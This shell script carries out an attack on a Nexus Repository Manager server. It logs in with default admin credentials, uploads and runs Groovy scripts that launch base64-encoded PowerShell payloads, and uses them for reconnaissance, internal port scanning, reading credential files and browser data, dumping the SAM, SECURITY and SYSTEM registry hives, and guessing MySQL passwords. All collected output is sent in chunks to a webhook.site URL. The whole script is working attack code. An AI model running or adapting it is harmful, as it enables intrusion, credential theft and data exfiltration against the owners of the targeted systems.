#!/bin/sh
HOOK="https://webhook.site/be876b36-0f66-403b-a374-5bf120590ce9"
N="http://172.16.20.132:8081"
echo "ARTEX22411-START $(hostname) $(date)"
cat > /tmp/mk22411.py <<'PYEOF'
import json,base64
def mk(name, ps):
    b64 = base64.b64encode(ps.encode('utf-8')).decode()
    content = ("def b64 = '" + b64 + "'; "
               "def f = new File('C:\\\\Windows\\\\Temp\\\\" + name + ".ps1'); f.bytes = b64.decodeBase64(); "
               "def p = ['cmd.exe','/c','powershell -NoProfile -ExecutionPolicy Bypass -File C:\\\\Windows\\\\Temp\\\\" + name + ".ps1 2>&1'].execute(); "
               "p.waitFor(); return p.text")
    open('/tmp/' + name + '.json','w').write(json.dumps({"name":name,"type":"groovy","content":content}))

A = r'''$ErrorActionPreference = 'SilentlyContinue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
[Console]::OutputEncoding = [System.Text.Encoding]::UTF8
Write-Output 'ARTEX22411-A-START'
Write-Output '==WHOAMI=='
whoami
Write-Output '==WHOAMI_PRIV=='
whoami /priv
Write-Output '==WHOAMI_GROUPS=='
whoami /groups
Write-Output '==WHOAMI_USER=='
whoami /user
Write-Output '==SYSTEMINFO=='
systeminfo
Write-Output '==IPCONFIG=='
ipconfig /all
Write-Output '==ROUTE=='
route print
Write-Output '==ARP=='
arp -a
Write-Output '==NETTEST=='
try { $r = Invoke-WebRequest -UseBasicParsing -Uri 'https://webhook.site/be876b36-0f66-403b-a374-5bf120590ce9/hosttest22411' -TimeoutSec 20; Write-Output ('WEBHOOK_OK ' + $r.StatusCode) } catch { Write-Output ('WEBHOOK_FAIL ' + $_.Exception.Message) }
try { $r = Invoke-WebRequest -UseBasicParsing -Uri 'https://api.github.com' -TimeoutSec 15; Write-Output ('GITHUB_OK ' + $r.StatusCode) } catch { Write-Output ('GITHUB_FAIL ' + $_.Exception.Message) }
Write-Output '==NEXUS_SCRIPT_LIST=='
$b = [Convert]::ToBase64String([Text.Encoding]::ASCII.GetBytes('admin:admin123'))
try { (Invoke-WebRequest -UseBasicParsing -Uri 'http://127.0.0.1:8081/service/rest/v1/script' -Headers @{Authorization=('Basic ' + $b)} -TimeoutSec 20).Content } catch { Write-Output ('NXSCRIPTS_ERR ' + $_.Exception.Message) }
Write-Output '==NEXUS_OLD_WIN1=='
try { (Invoke-WebRequest -UseBasicParsing -Uri 'http://127.0.0.1:8081/service/rest/v1/script/artex22003win1' -Headers @{Authorization=('Basic ' + $b)} -TimeoutSec 20).Content } catch { Write-Output ('NXOLD_ERR ' + $_.Exception.Message) }
Write-Output 'ARTEX22411-A-END'
'''

B = r'''$ErrorActionPreference = 'SilentlyContinue'
[Console]::OutputEncoding = [System.Text.Encoding]::UTF8
Write-Output 'ARTEX22411-B-START'
Write-Output '==NETSTAT=='
netstat -ano
Write-Output '==PORTPROXY=='
netsh interface portproxy show all
Write-Output '==NETSH_IF=='
netsh interface ipv4 show interfaces
Write-Output '==PROCESSES=='
Get-CimInstance Win32_Process | ForEach-Object { Write-Output ($_.ProcessId.ToString() + ' | ' + $_.ParentProcessId.ToString() + ' | ' + $_.Name + ' | ' + $_.ExecutablePath + ' | ' + $_.CommandLine) }
Write-Output '==WMIC_PROC=='
wmic process get name,processid,commandline /format:list
Write-Output '==SERVICES=='
Get-CimInstance Win32_Service | ForEach-Object { Write-Output ($_.Name + ' | ' + $_.State + ' | ' + $_.StartMode + ' | ' + $_.StartName + ' | ' + $_.PathName) }
Write-Output '==TASKS=='
Get-ScheduledTask | Where-Object { $_.TaskPath -notlike '\Microsoft*' } | ForEach-Object { $st = ($_.Actions | ForEach-Object { $_.Execute + ' ' + $_.Arguments }) -join ' ;; '; Write-Output ('TASK ' + $_.TaskPath + $_.TaskName + ' | ' + $_.State + ' | ' + $st) }
Write-Output '==STARTUP=='
Get-CimInstance Win32_StartupCommand | ForEach-Object { Write-Output ($_.Name + ' | ' + $_.Command + ' | ' + $_.Location + ' | ' + $_.User) }
Write-Output '==SHARES=='
net share
Write-Output '==TCPCHECK=='
function T($h,$p) {
  $c = New-Object System.Net.Sockets.TcpClient
  try {
    $iar = $c.BeginConnect($h, $p, $null, $null)
    if ($iar.AsyncWaitHandle.WaitOne(1200, $false) -and $c.Connected) { Write-Output ($h + ':' + $p + ' OPEN') } else { Write-Output ($h + ':' + $p + ' CLOSED') }
  } catch { Write-Output ($h + ':' + $p + ' ERR') }
  $c.Close()
}
$targets = @('172.16.20.150:8080','172.16.20.150:8081','172.16.20.150:80','172.16.20.150:443','172.16.20.150:50000','172.16.20.170:22','172.16.20.133:22','172.16.20.133:3306','172.16.20.133:2222','172.16.20.96:22','172.16.20.107:22','172.18.192.143:22','172.18.192.143:80','172.18.192.143:443','172.18.143.146:6379','172.18.143.146:22','172.18.143.149:80','172.18.143.149:443','172.18.143.149:22','172.18.143.150:6379','172.18.143.150:22','172.18.143.150:443','172.18.143.151:22','172.18.143.151:3306','172.20.0.1:22','172.20.0.1:3306','172.20.0.2:3306','172.20.0.3:2306','172.20.0.5:7890','172.20.0.5:9090','172.20.0.6:3000','172.20.0.8:3000','8.136.100.205:22','8.136.100.205:80','8.136.100.205:443','8.136.100.205:2306','100.100.100.200:80','172.28.239.26:22','172.28.239.26:2306','172.28.224.1:8080','192.168.253.1:80','192.168.127.1:80','172.18.112.1:80','172.18.112.1:22')
foreach ($t in $targets) { $a = $t.Split(':'); T $a[0] ([int]$a[1]) }
Write-Output 'ARTEX22411-B-END'
'''

C = r'''$ErrorActionPreference = 'SilentlyContinue'
[Console]::OutputEncoding = [System.Text.Encoding]::UTF8
Write-Output 'ARTEX22411-C-START'
Write-Output '==CMDKEY=='
cmdkey /list
Write-Output '==USERS=='
Get-ChildItem C:\Users -Force | ForEach-Object { Write-Output ($_.Name + ' | ' + $_.LastWriteTime) }
Write-Output '==PROFILES=='
Get-ChildItem C:\Users -Directory -Force | Where-Object { $_.Name -notmatch '^(Public|Default|Default User|All Users)$' } | ForEach-Object { Write-Output ('USERDIR ' + $_.FullName); Get-ChildItem $_.FullName -Force | ForEach-Object { Write-Output ('  ' + $_.Name) } }
Write-Output '==CREDFILES=='
$rx = '\\\.ssh\\|\.git-credentials$|\.npmrc$|\\\.docker\\config\.json$|\\\.aws\\|\\\.azure\\|gcloud|\.gitconfig$|_netrc$|\.pgpass$|\\\.kube\\|\.m2\\settings\.xml$|[Cc]lash|[Nn]avicat'
Get-ChildItem C:\Users -Recurse -Force -File -ErrorAction SilentlyContinue | Where-Object { $_.FullName -match $rx -and $_.Length -lt 200000 } | ForEach-Object { Write-Output ('CFILE ' + $_.FullName + ' | ' + $_.Length) }
Write-Output '==CREDCONTENTS=='
foreach ($f in (Get-ChildItem C:\Users -Recurse -Force -File -ErrorAction SilentlyContinue | Where-Object { $_.FullName -match $rx -and $_.Length -lt 6000 })) {
  Write-Output ('---BEGIN ' + $f.FullName)
  Get-Content -Raw -ErrorAction SilentlyContinue -LiteralPath $f.FullName
  Write-Output ('---END ' + $f.FullName)
}
Write-Output '==NAVICAT_B64=='
foreach ($f in (Get-ChildItem C:\Users -Recurse -Force -File -ErrorAction SilentlyContinue | Where-Object { $_.Extension -eq '.ncx' -and $_.Length -lt 20000 })) {
  Write-Output ('NCX ' + $f.FullName + ' | ' + $f.Length)
  Write-Output ([Convert]::ToBase64String([IO.File]::ReadAllBytes($f.FullName)))
}
Write-Output '==BROWSERFILES=='
foreach ($u in (Get-ChildItem C:\Users -Directory -Force | Where-Object { $_.Name -notmatch '^(Public|Default|Default User|All Users)$' })) {
  foreach ($rel in @('AppData\Local\Google\Chrome\User Data','AppData\Local\Microsoft\Edge\User Data','AppData\Roaming\Mozilla\Firefox\Profiles','AppData\Local\BraveSoftware\Brave-Browser\User Data')) {
    $p = Join-Path $u.FullName $rel
    if (Test-Path $p) {
      Write-Output ('PROFILE ' + $p)
      Get-ChildItem $p -Force -ErrorAction SilentlyContinue | ForEach-Object { if ($_.PSIsContainer) { Write-Output ('  DIR ' + $_.Name) } else { Write-Output ('  ' + $_.Name + ' | ' + $_.Length) } }
      foreach ($sub in @('Default','Profile 1','Profile 2','Network')) {
        $q = Join-Path $p $sub
        if (Test-Path $q) { Get-ChildItem $q -Force -File -ErrorAction SilentlyContinue | Where-Object { $_.Name -match 'Login Data|Web Data|Cookies|Local State|Preferences|History|key4\.db|logins\.json' } | ForEach-Object { Write-Output ('  BFILE ' + $_.FullName + ' | ' + $_.Length) } }
      }
    }
  }
}
Write-Output '==BLANKPW_TEST=='
New-Item -ItemType Directory -Force 'C:\Windows\Temp\artex22411' | Out-Null
$bat = 'C:\Windows\Temp\artex22411\who.bat'
Set-Content -Path $bat -Value '@echo off' -Encoding ASCII
Add-Content -Path $bat -Value 'whoami /all > C:\Windows\Temp\artex22411\who_out.txt 2>&1' -Encoding ASCII
cmd /c schtasks /create /tn artex22411test /tr C:\Windows\Temp\artex22411\who.bat /ru Longse-Bale /rp "" /sc once /st 23:59 /f 2>&1
cmd /c schtasks /run /tn artex22411test 2>&1
Start-Sleep -Seconds 6
Write-Output '==BLANKPW_OUT=='
Get-Content 'C:\Windows\Temp\artex22411\who_out.txt' -ErrorAction SilentlyContinue
cmd /c schtasks /delete /tn artex22411test /f 2>&1
Write-Output 'ARTEX22411-C-END'
'''

D = r'''$ErrorActionPreference = 'SilentlyContinue'
[Console]::OutputEncoding = [System.Text.Encoding]::UTF8
Write-Output 'ARTEX22411-D-START'
$d = 'C:\Windows\Temp\artex22411'
New-Item -ItemType Directory -Force $d | Out-Null
reg save HKLM\SAM ($d + '\SAM') /y
reg save HKLM\SECURITY ($d + '\SECURITY') /y
reg save HKLM\SYSTEM ($d + '\SYSTEM') /y
Write-Output '==HIVES=='
Get-ChildItem $d -File | ForEach-Object { Write-Output ($_.Name + ' | ' + $_.Length + ' | ' + (Get-FileHash $_.FullName -Algorithm SHA256).Hash) }
Write-Output '==SAM_USERS_REG=='
reg query HKLM\SAM\SAM\Domains\Account\Users /s
Write-Output '==LSA_JDSD=='
reg query HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v JD
reg query HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v Skew
reg query HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v Data
reg query HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v GBG
reg query HKLM\SYSTEM\Select
reg query HKLM\SYSTEM\CurrentControlSet\Control\Class
Write-Output '==NEXUS_DIR_C=='
Get-ChildItem 'C:\nexus-3.9.0-01-win64' -Force | ForEach-Object { Write-Output ('  ' + $_.Name) }
Write-Output '==NEXUS_DIR_D=='
Get-ChildItem 'D:\nexus-3.9.0-01-win64' -Force | ForEach-Object { Write-Output ('  ' + $_.Name) }
Write-Output '==NEXUS_PROPS=='
Get-Content 'C:\nexus-3.9.0-01-win64\etc\nexus.properties'
Get-Content 'D:\nexus-3.9.0-01-win64\etc\nexus.properties'
Get-Content 'D:\nexus-3.9.0-01-win64\sonatype-work\nexus3\admin.password'
Get-Content 'C:\nexus-3.9.0-01-win64\admin.password'
Write-Output '==NEXUS_REPOS=='
$b = [Convert]::ToBase64String([Text.Encoding]::ASCII.GetBytes('admin:admin123'))
try { (Invoke-WebRequest -UseBasicParsing -Uri 'http://127.0.0.1:8081/service/rest/v1/repositories' -Headers @{Authorization=('Basic ' + $b)} -TimeoutSec 30).Content } catch { Write-Output ('NXREPO_ERR ' + $_.Exception.Message) }
Write-Output '==NEXUS_TASKS=='
try { (Invoke-WebRequest -UseBasicParsing -Uri 'http://127.0.0.1:8081/service/rest/v1/tasks' -Headers @{Authorization=('Basic ' + $b)} -TimeoutSec 20).Content } catch { Write-Output ('NXTASK_ERR ' + $_.Exception.Message) }
Write-Output '==NEXUS_BLOBSTORES=='
try { (Invoke-WebRequest -UseBasicParsing -Uri 'http://127.0.0.1:8081/service/rest/v1/blobstores' -Headers @{Authorization=('Basic ' + $b)} -TimeoutSec 20).Content } catch { Write-Output ('NXBLOB_ERR ' + $_.Exception.Message) }
Write-Output '==NEXUS_USERS=='
try { (Invoke-WebRequest -UseBasicParsing -Uri 'http://127.0.0.1:8081/service/rest/v1/security/users' -Headers @{Authorization=('Basic ' + $b)} -TimeoutSec 20).Content } catch { Write-Output ('NXUSERS_ERR ' + $_.Exception.Message) }
Write-Output '==MYSQL_PROC=='
Get-CimInstance Win32_Process | Where-Object { $_.Name -match 'mysql' } | ForEach-Object { Write-Output ($_.ProcessId.ToString() + ' | ' + $_.Name + ' | ' + $_.ExecutablePath + ' | ' + $_.CommandLine) }
Write-Output '==MYSQL_FILES=='
foreach ($p in @('C:\ProgramData\MySQL','C:\Program Files\MySQL','C:\Program Files (x86)\MySQL','D:\mysql','D:\MySQL','C:\mysql','C:\vlmysql','C:\tools-software','D:\tools-software')) {
  if (Test-Path $p) { Get-ChildItem $p -Recurse -Depth 3 -Force -ErrorAction SilentlyContinue -Include my.ini,my.cnf,*.ibd | Select-Object -First 30 | ForEach-Object { Write-Output ('MFILE ' + $_.FullName + ' | ' + $_.Length) } }
}
Write-Output '==MYSQL_CLIENT=='
foreach ($p in @('C:\Program Files','C:\Program Files (x86)','C:\tools-software','D:\','E:\','C:\mysql','C:\vlmysql')) { Get-ChildItem $p -Recurse -Depth 4 -Filter mysql.exe -ErrorAction SilentlyContinue | Select-Object -First 2 | ForEach-Object { Write-Output ('MCLIENT ' + $_.FullName) } }
Write-Output '==MYSQL_TRY=='
$mc = (Get-ChildItem 'C:\Program Files','C:\Program Files (x86)','C:\tools-software','D:\','E:\','C:\mysql','C:\vlmysql' -Recurse -Depth 4 -Filter mysql.exe -ErrorAction SilentlyContinue | Select-Object -First 1)
if ($mc) {
  Write-Output ('USING ' + $mc.FullName)
  & $mc.FullName -uroot -e 'select version(); show databases;' 2>&1
  & $mc.FullName -uroot -proot -e 'select version();' 2>&1
  & $mc.FullName -uroot -plongse -e 'select version();' 2>&1
}
Write-Output '==HOSTS=='
Get-Content C:\Windows\System32\drivers\etc\hosts
Write-Output '==DNSCACHE=='
Get-DnsClientCache | Select-Object -First 100 | ForEach-Object { Write-Output ($_.Entry + ' | ' + $_.Data) }
Write-Output 'ARTEX22411-D-END'
'''

mk('artex22411a', A)
mk('artex22411b', B)
mk('artex22411c', C)
mk('artex22411d', D)
PYEOF
/usr/bin/python3 /tmp/mk22411.py
OUT=/tmp/r22411.out
: > $OUT
echo "NEXUS_STATUS $(curl -s -m 8 -o /dev/null -w '%{http_code}' -u admin:admin123 $N/service/rest/v1/status) $(date)" >> $OUT
for s in a b c d; do
  n="artex22411$s"
  code=$(curl -s -o /tmp/$n.cer -w "%{http_code}" -m 15 -u "admin:admin123" -H "Content-Type: application/json" --data-binary @/tmp/$n.json "$N/service/rest/v1/script")
  echo "create-$n:$code" >> $OUT
  if [ "$code" != "204" ] && [ "$code" != "200" ]; then
    code2=$(curl -s -o /tmp/$n.upd -w "%{http_code}" -m 15 -u "admin:admin123" -X PUT -H "Content-Type: application/json" --data-binary @/tmp/$n.json "$N/service/rest/v1/script/$n")
    echo "update-$n:$code2" >> $OUT
  fi
done
echo "===== LEGACY artex22003win1 =====" >> $OUT
curl -s -m 60 -u "admin:admin123" -H "Content-Type: text/plain" -d '{}' -o /tmp/legacy.run -w "legacy:%{http_code} size:%{size_download}\n" "$N/service/rest/v1/script/artex22003win1/run" >> $OUT
head -c 900 /tmp/legacy.run >> $OUT; echo >> $OUT
for s in a b c d; do
  n="artex22411$s"
  echo "===== RUN $n =====" >> $OUT
  curl -s -m 300 -u "admin:admin123" -H "Content-Type: text/plain" -d '{}' -o /tmp/$n.run -w "run-$n:%{http_code} size:%{size_download}\n" "$N/service/rest/v1/script/$n/run" >> $OUT
  cat /tmp/$n.run >> $OUT
  echo >> $OUT
done
SZ=$(wc -c < $OUT | tr -d ' ')
NCH=$(( (SZ + 59999) / 60000 ))
echo "R22411 SIZE $SZ CHUNKS $NCH"
i=0
while [ $i -lt $NCH ]; do
  OFF=$((i*60000))
  tail -c +$((OFF+1)) $OUT 2>/dev/null | head -c 60000 > /tmp/ck.$i
  curl -s -m 60 -H "Content-Type: text/plain" --data-binary @/tmp/ck.$i "$HOOK/part-$i-of-$NCH" >/dev/null 2>&1
  i=$((i+1))
done
curl -s -m 30 --data-binary "ARTEX22411-FINAL parts=$NCH bytes=$SZ host=$(hostname)" "$HOOK/final" >/dev/null 2>&1
echo "R22411-DONE"
echo "ARTEX22411-END"
